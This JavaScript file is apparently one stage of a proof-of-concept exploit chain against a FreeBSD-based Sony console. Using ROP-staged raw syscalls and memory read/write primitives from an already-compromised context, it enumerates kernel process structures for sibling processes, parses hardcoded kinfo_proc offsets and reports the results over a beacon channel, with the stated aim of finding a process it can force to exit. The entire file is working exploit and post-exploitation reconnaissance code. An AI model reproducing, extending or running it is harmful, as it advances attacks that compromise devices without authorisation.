// F-SIGIO step 2: name the same-session siblings (sid 55 on the 2026-12-11 run) so we can tell which
// one can be made to exit on demand. __sysctl(CTL_KERN=1, KERN_PROC=14, KERN_PROC_PID=1, pid) per pid.
// Partial read: oldlen=SIB_LEN (< sizeof kinfo_proc) -> kernel copies SIB_LEN bytes and returns -1/ENOMEM,
// so a filled buffer (ki_structsize at +0 != 0) is the success signal, not the return value.
// FreeBSD 11 amd64 kinfo_proc: structsize +0x0, pid +0x48, ppid +0x4c, pgid +0x50, sid +0x58,
// tdname +0x18a, wmesg +0x19b, comm +0x1bf. Sony may shift fields, so pid/sid are cross-checked and the
// printable strings are also reported raw.
// All in the poc_run ROP batch (poc_main cannot syscall on this payload). Read-only.

const SIB_SYSCTL = 0xca, SIB_GETPID = 20, SIB_LEN = 0x200; // comm ends at 0x1d3; 156 pids * ~0x220 fits the 160 KB arena
// last run: pid 232, siblings 55-78 and 222-229; cover the system block and our neighbourhood
const SIB_RANGES = [[1, 100], [205, 260]];

let sib = null;

function sib_sc(id, args) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }

function poc_run() {
  const backing = native_context.stage.backing;
  const seq = [];
  const add = (c) => { seq.push(c); return seq.length; };
  const pidSlot = add(sib_sc(SIB_GETPID, []));
  const ents = [];
  for (const [lo, hi] of SIB_RANGES) {
    for (let p = lo; p <= hi; p++) {
      const mib = malloc(16); write32(mib, 1); write32(mib + 4, 14); write32(mib + 8, 1); write32(mib + 12, p);
      const len = malloc(8); write64(len, BigInt(SIB_LEN));
      const buf = malloc(SIB_LEN);
      const slot = add(sib_sc(SIB_SYSCTL, [mib, 4, buf, len, 0, 0]));
      ents.push({ p, slot, buf: buf - backing, len: len - backing });
    }
  }
  sib = { pidSlot, ents };
  return seq;
}

function sib_str(off, max) {
  let s = '';
  for (let i = 0; i < max; i++) {
    const c = stage_view.getUint8(off + i);
    if (!c) break;
    s += c >= 0x20 && c < 0x7f ? String.fromCharCode(c) : '?';
  }
  return s;
}

function poc_main() {
  if (!sib) { beacon('SIB', 'state missing'); flush_beacons(); return; }
  try {
    const self = stage_view.getInt32(RESULT_OFF + sib.pidSlot * 8, true);
    beacon('SIB', `self pid=${self}`);
    flush_beacons();
    let filled = 0, rets = {};
    for (const e of sib.ents) {
      const ret = stage_view.getInt32(RESULT_OFF + e.slot * 8, true);
      rets[ret] = (rets[ret] || 0) + 1;
      const b = e.buf;
      const size = stage_view.getInt32(b, true);
      if (!size) continue;
      filled++;
      const kpid = stage_view.getInt32(b + 0x48, true), kppid = stage_view.getInt32(b + 0x4c, true);
      const kpg = stage_view.getInt32(b + 0x50, true), ksid = stage_view.getInt32(b + 0x58, true);
      const olen = stage_view.getInt32(e.len, true);
      beacon('SIB', `p=${e.p}${e.p === self ? '*' : ''} sz=0x${size.toString(16)} olen=0x${olen.toString(16)} pid=${kpid} ppid=${kppid} pgid=${kpg} sid=${ksid} ` +
        `comm="${sib_str(b + 0x1bf, 20)}" td="${sib_str(b + 0x18a, 17)}" wm="${sib_str(b + 0x19b, 9)}"`);
      flush_beacons();
    }
    // layout sanity: our own entry's raw printable runs, in case Sony moved comm
    const me = sib.ents.find((x) => x.p === self);
    if (me && stage_view.getInt32(me.buf, true)) {
      const runs = [];
      let cur = '', start = 0;
      for (let i = 0; i < SIB_LEN; i++) {
        const c = stage_view.getUint8(me.buf + i);
        if (c >= 0x20 && c < 0x7f) { if (!cur) start = i; cur += String.fromCharCode(c); }
        else { if (cur.length >= 4) runs.push(`0x${start.toString(16)}:${cur}`); cur = ''; }
      }
      beacon('SIB', 'self strings ' + runs.join(' | ').slice(0, 400));
      flush_beacons();
    }
    beacon('SIB', `DONE queried=${sib.ents.length} filled=${filled} rets=${JSON.stringify(rets)}`);
    flush_beacons();
  } catch (e) {
    beacon('SIB', `EXC ${String((e && e.message) || e).slice(0, 120)}`);
    flush_beacons();
  }
}
